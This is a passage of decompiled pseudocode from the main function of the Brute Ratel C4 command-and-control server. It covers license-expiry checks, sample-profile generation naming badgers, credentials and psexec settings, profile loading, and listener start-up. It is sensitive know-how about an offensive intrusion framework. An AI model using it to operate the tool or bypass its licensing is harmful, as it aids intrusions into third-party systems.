    v472.ext = ((2 * v554.wall) >> 31) + 0xDD7B17F80LL;
    v472.wall = v472.wall & 0x3FFFFFFF;
  }
  v472.loc = nullptr;
  v574.wall = v472.wall;
  v574.ext = v472.ext;
  v574.loc = nullptr;
  v492.str = (uint8 *)"01-02-2006";
  v492.len = 10;
  v508 = time.Time.Format(v574, v492);
  if ( v345 <= 3 )
    runtime.panicIndex(3, v508.len, v345);
  v509 = runtime.concatstring3(v394, *(_QWORD *)(v406 + 48), *(_QWORD *)(v406 + 56), &unk_90EFD8, 1, v508.str, v508.len);
  v418 = v509._0;
  v364 = v509._1;
  v510 = runtime.slicebytetostring(v393, v413, v358);
  v539 = main.main.func6(v418, v364, v510._0, v510._1);
  v350 = v539._1;
  v417 = v539._0;
  v385 = 2LL * v539._1;
  v105 = runtime.makeslice(&RTYPE_uint8, 2 * v350, 2 * v350);
  v106 = v350;
  v107 = v385;
  v108 = v417;
  v109 = 0;
  v110 = 0;
  while ( v106 > v109 )
  {
    v111 = *(_BYTE *)(v109 + v108);
    if ( v110 >= v107 )
      runtime.panicIndex(v110, v110, v107);
    *(_BYTE *)(v105 + v110) = a0123456789abcd[v111 >> 4];
    v112 = a0123456789abcd[v111 & 0xF];
    if ( v107 <= v110 + 1 )
      runtime.panicIndex(v110 + 1, v110, v107);
    *(_BYTE *)(v110 + v105 + 1) = v112;
    ++v109;
    v110 += 2LL;
  }
  v511 = runtime.slicebytetostring(0, v105, v107);
  *((_QWORD *)&xmmword_B59760 + 1) = v511._1;
  if ( dword_B89DB0 != 0 )
  {
    v113 = runtime.gcWriteBarrier2();
    *v113 = (void *)v511._0;
    v113[1] = (void *)xmmword_B59760;
  }
  *(_QWORD *)&xmmword_B59760 = v511._0;
  if ( v359 < 2 )
    runtime.panicSliceAcap(v511._0, v511._1, 2);
  v512 = runtime.slicebytetostring(v392, v413, 2);
  v513 = strconv.Atoi(v512._0, v512._1);
  v301 = v513._0;
  v302 = v513._1;
  v351 = v513._0;
  if ( v513._1 != 0 )
  {
    os.Exit(0);
    v301 = v351;
  }
  if ( v359 < 5 )
    runtime.panicSliceAcap(v301, v302, 5);
  v514 = runtime.slicebytetostring(v391, v428 + v386 + 3, 2);
  v515 = strconv.Atoi(v514._0, v514._1);
  v303 = v515._0;
  v304 = v515._1;
  v367 = v515._0;
  if ( v515._1 != 0 )
  {
    os.Exit(0);
    v303 = v367;
  }
  if ( v359 < 0xA )
    runtime.panicSliceAcap(v303, v304, 10);
  v516 = runtime.slicebytetostring(v390, v428 + v386 + 6, 4);
  v517 = strconv.Atoi(v516._0, v516._1);
  v305 = v517._0;
  v348 = v517._0;
  if ( v517._1 != 0 )
  {
    os.Exit(0);
    v305 = v348;
  }
  v482 = 0;
  v483 = 0;
  v484 = 0;
  v114 = runtime.convT64(v305);
  *(_QWORD *)&v482 = &RTYPE_int;
  *((_QWORD *)&v482 + 1) = v114;
  v115 = runtime.convT64(v351);
  *(_QWORD *)&v483 = &RTYPE_int;
  *((_QWORD *)&v483 + 1) = v115;
  v116 = runtime.convT64(v367);
  *(_QWORD *)&v484 = &RTYPE_int;
  *((_QWORD *)&v484 + 1) = v116;
  v518 = fmt.Sprintf("%04d-%02d-%02d", 14, &v482, 3, 3);
  v568 = time.Parse("2006-01-02", 10, v518._0, v518._1);
  v306 = v568._0;
  v307 = v568._1;
  v308 = v568._2;
  if ( v568._3 != 0 )
  {
    v383 = v568._0;
    v382 = v568._1;
    v429 = v568._2;
    os.Exit(0);
    v306 = v383;
    v308 = v429;
    v307 = v382;
  }
  v469 = v306;
  v470 = v307;
  v471 = v308;
  if ( v306 < 0 )
  {
    v306 = (unsigned __int64)(2 * v306) >> 31;
    v307 = v306 + 0xDD7B17F80LL;
  }
  v347 = v307;
  v555 = time.Now(v306);
  v309 = v555._1;
  v468 = v555;
  v117 = v347 - 0xE7791F700LL;
  if ( v555._0 < 0 )
    v309 = ((unsigned __int64)(2LL * v555._0) >> 31) + 0xDD7B17F80LL;
  if ( (__int64)(v309 - 0xE7791F700LL) > v117 )
  {
    v118 = main.ifsc((__int64)off_B4FB70, qword_B4FB78, qword_B4FB80);
    v456 = 0;
    v519 = runtime.slicebytetostring(0, v118, v119);
    v120 = runtime.convTstring(v519._0, v519._1);
    *(_QWORD *)&v456 = &RTYPE_string;
    *((_QWORD *)&v456 + 1) = v120;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, &v456, 1, 1);
    os.Exit(0);
  }
  v339 = 58;
  v121 = bytes.Index(&v339, 1, v117, v378, 1);
  if ( v377 < v121 + 1 )
    runtime.panicSliceB(v121 + 1, v122);
  v338 = 58;
  v386 = v378 - v121;
  v385 = v377 - v121 - 1;
  v384 = ((1 - (v378 - v121)) >> 63) & (v121 + 1);
  v123 = bytes.Index(&v338, 1, v384, v378, 1);
  if ( v123 + 1 > v385 )
    runtime.panicSliceB(v123 + 1, v124);
  v430 = (char *)(v428 + v384);
  v337 = 58;
  v386 = v386 - v123 - 2;
  v385 = (-(__int64)v386 >> 63) & (v123 + 1);
  v125 = bytes.Index(&v337, 1, v385, v378, 1);
  if ( v377 < v125 + 1 )
    runtime.panicSliceB(v125 + 1, v126);
  v430 += v385;
  v336 = 58;
  v385 = v378 - v125;
  v384 = v377 - v125;
  v381 = v377 - v125 - 1;
  v380 = ((1 - (v378 - v125)) >> 63) & (v125 + 1);
  v127 = bytes.Index(&v336, 1, v380, v378, 1);
  if ( v127 + 1 > v381 )
    runtime.panicSliceB(v127 + 1, v128);
  v335 = 58;
  v129 = bytes.Index(&v335, 1, ((__int64)(2 - (v385 - v127)) >> 63) & (v127 + 1), v385 - v127 - 2, 1);
  if ( v129 > v386 )
    runtime.panicSliceAcap(v129, v130, v129);
  qword_B4FC78 = v129;
  qword_B4FC80 = v386;
  if ( dword_B89DB0 != 0 )
  {
    v132 = runtime.gcWriteBarrier2();
    v131 = v430;
    *v132 = v430;
    v132[1] = off_B4FC70;
  }
  else
  {
    v131 = v430;
  }
  off_B4FC70 = v131;
  v334 = 58;
  v133 = bytes.Index(&v334, 1, v131, v378, 1);
  if ( v377 < v133 + 1 )
    runtime.panicSliceB(v133 + 1, v134);
  v333 = 58;
  v386 = v378 - v133;
  v385 = v377 - v133;
  v384 = v377 - v133 - 1;
  v381 = ((1 - (v378 - v133)) >> 63) & (v133 + 1);
  v135 = bytes.Index(&v333, 1, v381, v378, 1);
  if ( v135 + 1 > v384 )
    runtime.panicSliceB(v135 + 1, v136);
  v430 = (char *)(v428 + v381);
  v384 = v135;
  v332 = 58;
  v386 -= v135;
  v381 = ((__int64)(2 - v386) >> 63) & (v135 + 1);
  v137 = bytes.Index(&v332, 1, v381, v378, 1);
  if ( v377 < v137 + 1 )
    runtime.panicSliceB(v137 + 1, v138);
  v430 += v381;
  v385 -= v384;
  v331 = 58;
  v384 = v377 - v137;
  v381 = v378 - v137;
  v380 = v377 - v137 - 1;
  v379 = ((1 - (v378 - v137)) >> 63) & (v137 + 1);
  v139 = bytes.Index(&v331, 1, v379, v378, 1);
  if ( v139 + 1 > v380 )
    runtime.panicSliceB(v139 + 1, v140);
  v330 = 58;
  v385 -= 2LL;
  v141 = bytes.Index(&v330, 1, ((__int64)(2 - (v381 - v139)) >> 63) & (v139 + 1), v381 - v139 - 2, 1);
  if ( v141 + 1 > v385 )
    runtime.panicSliceB(v141 + 1, v142);
  v329 = 58;
  v353 = v386 - v141 - 3;
  v386 = ((__int64)(3 - (v386 - v141)) >> 63) & (v141 + 1);
  v143 = bytes.Index(&v329, 1, v386, v378, 1);
  if ( v377 < v143 + 1 )
    runtime.panicSliceB(v143 + 1, v144);
  v409 = &v430[v386];
  v328 = 58;
  v386 = v377 - v143;
  v385 = v378 - v143;
  v384 = v377 - v143 - 1;
  v381 = ((1 - (v378 - v143)) >> 63) & (v143 + 1);
  v145 = bytes.Index(&v328, 1, v381, v378, 1);
  if ( v145 + 1 > v384 )
    runtime.panicSliceB(v145 + 1, v146);
  v430 = (char *)(v428 + v381);
  v384 = v145;
  v327 = 58;
  v385 -= v145;
  v381 = ((__int64)(2 - v385) >> 63) & (v145 + 1);
  v147 = bytes.Index(&v327, 1, v381, v378, 1);
  if ( v377 < v147 + 1 )
    runtime.panicSliceB(v147 + 1, v148);
  v386 -= v384;
  v430 += v381;
  v326 = 58;
  v384 = v377 - v147;
  v381 = v378 - v147;
  v380 = v377 - v147 - 1;
  v379 = ((1 - (v378 - v147)) >> 63) & (v147 + 1);
  v149 = bytes.Index(&v326, 1, v379, v378, 1);
  if ( v149 + 1 > v380 )
    runtime.panicSliceB(v149 + 1, v150);
  v325 = 58;
  v384 = v386 - 2;
  v151 = bytes.Index(&v325, 1, ((__int64)(2 - (v381 - v149)) >> 63) & (v149 + 1), v381 - v149 - 2, 1);
  if ( v151 + 1 > v384 )
    runtime.panicSliceB(v151 + 1, v152);
  v324 = 58;
  v153 = bytes.Index(&v324, 1, ((__int64)(3 - (v385 - v151)) >> 63) & (v151 + 1), v385 - v151 - 3, 1);
  if ( v153 > v353 )
    runtime.panicSliceAcap(v153, v154, v153);
  v352 = v153;
  v480 = 0;
  v481 = 0;
  v155 = runtime.convTslice(off_B4FC70, qword_B4FC78, qword_B4FC80);
  *(_QWORD *)&v480 = &`RTYPE_[]uint8`;
  *((_QWORD *)&v480 + 1) = v155;
  v156 = runtime.convTslice(v409, v352, v353);
  *(_QWORD *)&v481 = &`RTYPE_[]uint8`;
  *((_QWORD *)&v481 + 1) = v156;
  v520 = fmt.Sprintf("Licensed to: %s (%s)", 20, &v480, 2, 2);
  qword_B59758 = v520._1;
  if ( dword_B89DB0 != 0 )
  {
    v157 = runtime.gcWriteBarrier2();
    *v157 = (void *)v520._0;
    v157[1] = (void *)qword_B59750;
  }
  qword_B59750 = v520._0;
  v455 = 0;
  v158 = runtime.convTstring(sRetrace212.str, sRetrace212.len);
  *(_QWORD *)&v455 = &RTYPE_string;
  *((_QWORD *)&v455 + 1) = v158;
  v386 = v351 - 1;
  fmt.Fprintf(`go.itab.*os.File,*io.Writer`, qword_B59350, "\nBrute Ratel [%s]\n", 18, &v455, 1, 1);
  v454 = 0;
  v159 = runtime.convTstring(qword_B59750, qword_B59758);
  *(_QWORD *)&v454 = &RTYPE_string;
  *((_QWORD *)&v454 + 1) = v159;
  fmt.Fprintf(`go.itab.*os.File,*io.Writer`, qword_B59350, &unk_84C19B, 3, &v454, 1, 1);
  v482 = 0;
  v483 = 0;
  v484 = 0;
  v160 = runtime.convT64(v367);
  *(_QWORD *)&v482 = &RTYPE_int;
  *((_QWORD *)&v482 + 1) = v160;
  if ( qword_B4FC58 <= v386 )
    runtime.panicIndex(v386, v161, qword_B4FC58);
  v162 = runtime.convTstring(off_B4FC50[2 * v386], off_B4FC50[2 * v386 + 1]);
  *(_QWORD *)&v483 = &RTYPE_string;
  *((_QWORD *)&v483 + 1) = v162;
  v163 = runtime.convT64(v348);
  *(_QWORD *)&v484 = &RTYPE_int;
  *((_QWORD *)&v484 + 1) = v163;
  v521 = fmt.Sprintf("%02d %s %04d", 12, &v482, 3, 3);
  qword_B59738 = v521._1;
  if ( dword_B89DB0 != 0 )
  {
    v164 = runtime.gcWriteBarrier2();
    *v164 = (void *)v521._0;
    v164[1] = (void *)qword_B59730;
  }
  qword_B59730 = v521._0;
  v453 = 0;
  v165 = runtime.convTstring(v521._0, qword_B59738);
  *(_QWORD *)&v453 = &RTYPE_string;
  *((_QWORD *)&v453 + 1) = v165;
  fmt.Fprintf(`go.itab.*os.File,*io.Writer`, qword_B59350, "License valid till: %s\n\n", 24, &v453, 1, 1);
  v166 = fmt.Fprintf(
           `go.itab.*os.File,*io.Writer`,
           qword_B59350,
           "To check for updates, visit: [https://bruteratel.com/tabs/download]\n\n",
           69,
           0,
           0,
           0);
  v556 = time.Now(v166);
  v467 = v556;
  v167 = off_B4DA10;
  if ( off_B4DA10 == (__int64 *)&off_B539E0 )
    v167 = nullptr;
  if ( v556._0 < 0 )
  {
    v467._1 = ((unsigned __int64)(2LL * v556._0) >> 31) + 0xDD7B17F80LL;
    v467._0 = v467._0 & 0x3FFFFFFF;
  }
  v467._2 = v167;
  v540 = time.Time.Zone(v467._0, v467._1);
  qword_B59798 = v540._1;
  if ( dword_B89DB0 != 0 )
  {
    v168 = runtime.gcWriteBarrier2();
    *v168 = (void *)v540._0;
    v168[1] = (void *)qword_B59790;
  }
  qword_B59790 = v540._0;
  if ( qword_B59CD8 <= 1
    || ((v169 = *(_QWORD *)(qword_B59CD0 + 24), v170 = *(_QWORD *)(qword_B59CD0 + 16), v169 != 6)
     || *(_DWORD *)v170 != 1952543277
     || *(_WORD *)(v170 + 4) != 27749)
    && (v169 != 7 || *(_DWORD *)v170 != 1634872621 || *(_WORD *)(v170 + 4) != 25972 || *(_BYTE *)(v170 + 6) != 108) )
  {
    v204 = main.printDefaultHelp(v540._0);
LABEL_210:
    runtime.deferreturn(v204, v206, v205, v207, v208, v209, v210, v211, v212);
    return;
  }
  v541 = `flag.(*FlagSet).Parse`(qword_B59020, qword_B59CD0 + (((2 - qword_B59CE0) >> 63) & 0x20uLL), qword_B59CD8 - 2);
  v322 = v541._0;
  if ( v541._0 != 0 )
  {
    v542 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v541._0 + 24LL))(v541._1);
    v465 = 0;
    v171 = runtime.convTstring(v542._0, v542._1);
    *(_QWORD *)&v465 = &RTYPE_string;
    *((_QWORD *)&v465 + 1) = v171;
    v322 = log.Fatalf("Error: %s", 9, &v465, 1, 1);
  }
  if ( *(_BYTE *)qword_B59060 != 0 )
  {
    v534 = os.OpenFile("sampleprofile.conf", 18, 66, 384);
    v408 = (`*os.File`)v534._0;
    if ( v534._1 != 0 )
    {
      v543 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v534._1 + 24LL))(v286);
      v465 = 0;
      v287 = runtime.convTstring(v543._0, v543._1);
      *(_QWORD *)&v465 = &RTYPE_string;
      *((_QWORD *)&v465 + 1) = v287;
      v535 = fmt.Sprintf("Error creating file 'sampleprofile.conf': %s", 44, &v465, 1, 1);
      main.verbosity_logger(v535._0, v535._1);
    }
    qmemcpy(v488, &off_91D8B8, sizeof(v488));
    v488[1] = sAdminListAdmin;
    v488[3] = sFileUploadChun_0;
    v488[5] = sC2Handler00008;
    v488[7] = sUserListBruteB;
    v488[9] = sBadgersB0IdO;
    v488[11] = sCredentialsCre;
    v488[13] = sAutorunsSetChi;
    v488[15] = sClickScriptDis;
    v488[17] = (string)xmmword_B4DEC0;
    v488[19] = sPayloadConfigT;
    v488[21] = sCommEncKeyWeij;
    v488[23] = sSslCertCertPem;
    v488[25] = sRegisterDllReg;
    v488[27] = sRegisterPeRegi;
    v488[29] = sRegisterPeInli_7;
    v488[31] = sRegisterObjReg;
    v488[33] = sAutoSaveTrue;
    v488[35] = sPsexecConfigTh;
    v488[37] = sWebhookListene_0;
    v536 = runtime.concatstrings(0, v488, 39, 39);
    if ( v536._1 > -v536._0 )
    {
      if ( v536._0 != 0 )
        runtime.panicunsafeslicelen();
      runtime.panicunsafeslicenilptr();
    }
    *(_2__QWORDs *)&v576.array = v536;
    v576.cap = v536._1;
    v538 = `os.(*File).Write`(v408, v576)._1;
    if ( v538.tab != nullptr )
    {
      v544 = ((_2__QWORDs (__golang *)(void *))*((_QWORD *)v538.tab + 3))(v538.data);
      v465 = 0;
      v288 = runtime.convTstring(v544._0, v544._1);
      *(_QWORD *)&v465 = &RTYPE_string;
      *((_QWORD *)&v465 + 1) = v288;
      v537 = fmt.Sprintf("Error writing to 'sampleprofile.conf': %s", 41, &v465, 1, 1);
      main.verbosity_logger(v537._0, v537._1);
    }
    v452[0] = &RTYPE_string;
    v452[1] = &sSampleProfileS;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v452, 1, 1);
    v451[0] = &RTYPE_string;
    v451[1] = &sDoNotForgetToR;
    fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v451, 1, 1);
    v450[0] = main.main.func9;
    v450[1] = v408;
    v403 = v450;
    v204 = runtime.deferprocStack((unsigned int)&v402, v290, v289, v291, v292, v293, v294, v295, v296);
    if ( v204 == 0 )
    {
      runtime.deferreturn(0, v206, v205, v207, v208, v209, v210, v211, v212);
      return;
    }
    goto LABEL_210;
  }
  nec_Dirs = main.make_nec_Dirs(v322);
  nec_Maps = main.make_nec_Maps(nec_Dirs);
  qword_B89908 = 0;
  v174 = main.GenNonce((__int64)nec_Maps);
  if ( v175 < 0x10 )
    runtime.panicSliceAlen(v174, v175, 16);
  qword_B59788 = 16;
  if ( dword_B89DB0 != 0 )
  {
    v176 = runtime.gcWriteBarrier2();
    *v176 = (void *)v174;
    v176[1] = (void *)qword_B59780;
  }
  qword_B59780 = v174;
  main.GenRandomBytes(8);
  v557 = runtime.stringtoslicebyte(0);
  qword_B59A38 = v557._1;
  qword_B59A40 = v557._2;
  if ( dword_B89DB0 != 0 )
  {
    v177 = runtime.gcWriteBarrier2();
    *v177 = (void *)v557._0;
    v177[1] = (void *)qword_B59A30;
  }
  qword_B59A30 = v557._0;
  v178 = qword_B59040;
  if ( *(_QWORD *)(qword_B59040 + 8) != 0 )
  {
    v178 = *(_QWORD *)qword_B59040;
    qword_B59788 = *(_QWORD *)(qword_B59040 + 8);
    if ( dword_B89DB0 != 0 )
    {
      v179 = runtime.gcWriteBarrier2();
      *v179 = (void *)v178;
      v179[1] = (void *)qword_B59780;
    }
    qword_B59780 = v178;
  }
  main.check_deps(v178);
  if ( *(_QWORD *)(qword_B59068 + 8) != 0 )
  {
    v465 = 0;
    v247 = runtime.convTstring(*(_QWORD *)qword_B59068, *(_QWORD *)(qword_B59068 + 8));
    *(_QWORD *)&v465 = &RTYPE_string;
    *((_QWORD *)&v465 + 1) = v247;
    v527 = fmt.Sprintf("Restoring saved profile: %s", 27, &v465, 1, 1);
    main.verbosity_logger(v527._0, v527._1);
    v528 = os.OpenFile(*(_QWORD *)qword_B59068, *(_QWORD *)(qword_B59068 + 8), 0, 0);
    v344 = v528._1;
    v414 = v248;
    v421 = v528._0;
    v437 = (`map[string]interface {}` *)runtime.newobject(&`RTYPE_map[string]interface {}`);
    v249 = runtime.makemap_small(v437);
    if ( dword_B89DB0 != 0 )
    {
      v256 = runtime.gcWriteBarrier2();
      *v256 = (void *)v249;
      v257 = v437;
      v256[1] = *v437;
    }
    else
    {
      v257 = v437;
    }
    *v257 = (`map[string]interface {}`)v249;
    if ( v344 != 0 )
    {
      v545 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v344 + 24))(v414);
      v475 = 0;
      v474[0] = &RTYPE_string;
      v474[1] = &sFileReadError;
      v276 = runtime.convTstring(v545._0, v545._1);
      *(_QWORD *)&v475 = &RTYPE_string;
      *((_QWORD *)&v475 + 1) = v276;
      v277 = fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v474, 2, 2);
      runtime.deferreturn(v277, v279, v278, v280, v281, v282, v283, v284, v285);
      return;
    }
    v440[0] = main.main.func11;
    v440[1] = v421;
    v399 = v440;
    v204 = runtime.deferprocStack((unsigned int)&v398, v250, v421, v251, v252, v253, v254, v255, (_DWORD)v256);
    if ( v204 != 0 )
      goto LABEL_210;
    v571 = io.ReadAll(`go.itab.*os.File,*io.Reader`, v421);
    v317 = v571._0;
    v318 = v571._1;
    v319 = v571._2;
    if ( v571._3 != 0 )
    {
      v370 = v571._1;
      v372 = v571._2;
      v422 = v571._0;
      v546 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v571._3 + 24LL))(v258);
      v465 = 0;
      v259 = runtime.convTstring(v546._0, v546._1);
      *(_QWORD *)&v465 = &RTYPE_string;
      *((_QWORD *)&v465 + 1) = v259;
      v529 = fmt.Sprintf("Error reading config: %s", 24, &v465, 1, 1);
      main.verbosity_logger(v529._0, v529._1);
      os.Exit(0);
      v317 = v422;
      v319 = v372;
      v318 = v370;
    }
    v260 = `encoding/json.Unmarshal`(v317, v318, v319, &`RTYPE_*map[string]interface {}`);
    if ( v260 != 0 )
    {
      v547 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v260 + 24))(v261);
      v480 = 0;
      v481 = 0;
      v265 = runtime.convTstring(v547._0, v547._1);
      *(_QWORD *)&v480 = &RTYPE_string;
      *((_QWORD *)&v480 + 1) = v265;
      v266 = runtime.convTstring(*(_QWORD *)qword_B59068, *(_QWORD *)(qword_B59068 + 8));
      *(_QWORD *)&v481 = &RTYPE_string;
      *((_QWORD *)&v481 + 1) = v266;
      v533 = fmt.Sprintf(
               "Error reading config: %s. Validate your json profile with 'cat %s | jq' command",
               79,
               &v480,
               2,
               2);
      v267 = main.verbosity_logger(v533._0, v533._1);
      runtime.deferreturn(v267, v269, v268, v270, v271, v272, v273, v274, v275);
      return;
    }
    if ( *(_QWORD *)(qword_B59058 + 8) != 0 )
    {
      v465 = 0;
      v262 = runtime.convTstring(*(_QWORD *)qword_B59058, *(_QWORD *)(qword_B59058 + 8));
      *(_QWORD *)&v465 = &RTYPE_string;
      *((_QWORD *)&v465 + 1) = v262;
      v530 = fmt.Sprintf("Ignoring C4 profile: %s", 23, &v465, 1, 1);
      main.verbosity_logger(v530._0, v530._1);
    }
    main.ratel_config_parser((__int64)*v437);
    goto LABEL_193;
  }
  v569 = os.Stat("autosave.profile", 16);
  v310 = v569._0;
  v311 = v569._1;
  v312 = v569._2;
  v313 = v569._3;
  if ( v569._2 == 0 )
  {
    if ( *(_BYTE *)qword_B59070 == 0 )
    {
      v449[0] = &RTYPE_string;
      v449[1] = &sYouAreStarting;
      fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v449, 1, 1);
      v448[0] = &RTYPE_string;
      v448[1] = &sTheAutosavePro;
      fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v448, 1, 1);
      v447[0] = &RTYPE_string;
      v447[1] = &off_911EF0;
      fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v447, 1, 1);
      v446[0] = &RTYPE_string;
      v446[1] = &sToStartANewSer;
      fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v446, 1, 1);
      v445[0] = &RTYPE_string;
      v445[1] = &sToKnowMoreYouC;
      fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v445, 1, 1);
      v444[0] = &RTYPE_string;
      v444[1] = &sAndRemember5Mi;
      fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v444, 1, 1);
      v443[0] = &RTYPE_string;
      v443[1] = &unk_910EE0;
      v238 = fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v443, 1, 1);
      runtime.deferreturn(v238, v240, v239, v241, v242, v243, v244, v245, v246);
      return;
    }
    main.verbosity_logger((__int64)"Overwriting existing autosaved profile", 38);
    v573 = os.Remove("autosave.profile", 16);
    LODWORD(v310) = v573._0;
    LODWORD(v311) = v573._1;
    v312 = v573._2;
    LODWORD(v313) = v573._3;
    LODWORD(v180) = v573._4;
  }
  if ( *(_QWORD *)(qword_B59058 + 8) != 0 )
  {
    v438 = (`map[string]interface {}` *)runtime.newobject(&`RTYPE_map[string]interface {}`);
    v193 = runtime.makemap_small(v438);
    if ( dword_B89DB0 != 0 )
    {
      v195 = runtime.gcWriteBarrier2();
      *v195 = (void *)v193;
      v194 = v438;
      v195[1] = *v438;
    }
    else
    {
      v194 = v438;
    }
    *v194 = (`map[string]interface {}`)v193;
    v465 = 0;
    v196 = runtime.convTstring(*(_QWORD *)qword_B59058, *(_QWORD *)(qword_B59058 + 8));
    *(_QWORD *)&v465 = &RTYPE_string;
    *((_QWORD *)&v465 + 1) = v196;
    v523 = fmt.Sprintf("Loading profile: %s", 19, &v465, 1, 1);
    main.verbosity_logger(v523._0, v523._1);
    v524 = os.OpenFile(*(_QWORD *)qword_B59058, *(_QWORD *)(qword_B59058 + 8), 0, 0);
    if ( v524._1 != 0 )
    {
      v548 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v524._1 + 24LL))(v197);
      v477 = 0;
      v476[0] = &RTYPE_string;
      v476[1] = &sFileReadError;
      v228 = runtime.convTstring(v548._0, v548._1);
      *(_QWORD *)&v477 = &RTYPE_string;
      *((_QWORD *)&v477 + 1) = v228;
      v229 = fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v476, 2, 2);
      runtime.deferreturn(v229, v231, v230, v232, v233, v234, v235, v236, v237);
      return;
    }
    v407 = v524._0;
    v441[0] = main.main.func10;
    v441[1] = v524._0;
    v401 = v441;
    v204 = runtime.deferprocStack((unsigned int)&v400, 0, (unsigned int)v441, v198, v199, v200, v201, v202, v203);
    if ( v204 != 0 )
      goto LABEL_210;
    v570 = io.ReadAll(`go.itab.*os.File,*io.Reader`, v407);
    v314 = v570._0;
    v315 = v570._1;
    v316 = v570._2;
    if ( v570._3 != 0 )
    {
      v373 = v570._2;
      v371 = v570._1;
      v423 = v570._0;
      v549 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v570._3 + 24LL))(v213);
      v465 = 0;
      v214 = runtime.convTstring(v549._0, v549._1);
      *(_QWORD *)&v465 = &RTYPE_string;
      *((_QWORD *)&v465 + 1) = v214;
      v525 = fmt.Sprintf("Error reading config: %s", 24, &v465, 1, 1);
      main.verbosity_logger(v525._0, v525._1);
      os.Exit(0);
      v314 = v423;
      v316 = v373;
      v315 = v371;
    }
    v215 = `encoding/json.Unmarshal`(v314, v315, v316, &`RTYPE_*map[string]interface {}`);
    if ( v215 != 0 )
    {
      v550 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v215 + 24))(v216);
      v480 = 0;
      v481 = 0;
      v217 = runtime.convTstring(v550._0, v550._1);
      *(_QWORD *)&v480 = &RTYPE_string;
      *((_QWORD *)&v480 + 1) = v217;
      v218 = runtime.convTstring(*(_QWORD *)qword_B59058, *(_QWORD *)(qword_B59058 + 8));
      *(_QWORD *)&v481 = &RTYPE_string;
      *((_QWORD *)&v481 + 1) = v218;
      v526 = fmt.Sprintf(
               "Error reading config: %s. Validate your json profile with 'cat %s | jq' command",
               79,
               &v480,
               2,
               2);
      v219 = main.verbosity_logger(v526._0, v526._1);
      runtime.deferreturn(v219, v221, v220, v222, v223, v224, v225, v226, v227);
      return;
    }
    main.ratel_config_parser((__int64)*v438);
    goto LABEL_193;
  }
  if ( *(_QWORD *)(qword_B59028 + 8) != 0
    && *(_QWORD *)(qword_B59030 + 8) != 0
    && *(_QWORD *)(qword_B59038 + 8) != 0
    && *(_QWORD *)(qword_B59048 + 8) != 0
    && *(_QWORD *)(qword_B59050 + 8) != 0 )
  {
    main.verify_ssl_certificate(v310, v311, v312, v313, v180);
    v465 = 0;
    v192 = runtime.convTstring(qword_B59780, qword_B59788);
    *(_QWORD *)&v465 = &RTYPE_string;
    *((_QWORD *)&v465 + 1) = v192;
    v522 = fmt.Sprintf("Using comm-encryption key: %s", 29, &v465, 1, 1);
    main.verbosity_logger(v522._0, v522._1);
LABEL_193:
    runtime.newproc(&off_895620);
    v531 = runtime.slicebytetostring(v389, v409, v352);
    v263 = main.main.func7(&v388, 16, 16, v531._0, v531._1);
    v558 = (time.Time)time.Now(v263);
    v466 = v558;
    if ( (v558.wall & 0x8000000000000000LL) != 0LL )
    {
      v466.ext = ((2 * v558.wall) >> 31) + 0xDD7B17F80LL;
      v466.wall = v466.wall & 0x3FFFFFFF;
    }
    v466.loc = nullptr;
    v575.wall = v466.wall;
    v575.ext = v466.ext;
    v575.loc = nullptr;
    v493.str = (uint8 *)"01-02-2006 15:04:05";
    v493.len = 19;
    v532 = time.Time.Format(v575, v493);
    qword_B59748 = v532.len;
    if ( dword_B89DB0 != 0 )
    {
      v264 = runtime.gcWriteBarrier2();
      *v264 = v532.str;
      v264[1] = (void *)qword_B59740;
    }
    qword_B59740 = (__int64)v532.str;
    `sync.(*WaitGroup).Add`(&stru_B89D60, 1);
    runtime.newproc(&off_895650);
    `sync.(*WaitGroup).Wait`(&stru_B89D60);
    goto LABEL_210;
  }
  v442[0] = &RTYPE_string;
  v442[1] = &sC2HostAdminUse;
  fmt.Fprintln(`go.itab.*os.File,*io.Writer`, qword_B59350, v442, 1, 1);
  v465 = 0;
  if ( qword_B59CD8 == 0 )
    runtime.panicIndex(0, v181, 0);
  v182 = runtime.convTstring(*(_QWORD *)qword_B59CD0, *(_QWORD *)(qword_B59CD0 + 8));
  *(_QWORD *)&v465 = &RTYPE_string;
  *((_QWORD *)&v465 + 1) = v182;
  fmt.Fprintf(`go.itab.*os.File,*io.Writer`, qword_B59358, "\nUsage: %s \n", 12, &v465, 1, 1);
  `flag.(*FlagSet).PrintDefaults`(qword_B59020);
  runtime.deferreturn(v183, v185, v184, v186, v187, v188, v189, v190, v191);
}


/* ---- main.main.func1  @ ./brute_ratel.go:1424  ---- */
// main.main.func1
_3__QWORDs __golang main.main.func1(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4)
{
  __int64 v4; // r14
  __int64 v5; // rax
  unsigned __int64 v6; // rbx
  __int64 v7; // rdx
  unsigned __int64 v8; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v10; // rdi
  bool v11; // cc
  __int64 v12; // rax
  unsigned __int64 v13; // rbx
  __int64 v14; // rdx
  unsigned __int64 v15; // rsi
  unsigned __int64 j; // rax
  unsigned __int64 v17; // r9
  bool v18; // cc
  __int64 v19; // rbx
  unsigned __int64 k; // rax
  __int64 v24; // [rsp+58h] [rbp-110h]
  __int64 v25; // [rsp+60h] [rbp-108h]
  unsigned __int64 v26; // [rsp+68h] [rbp-100h]
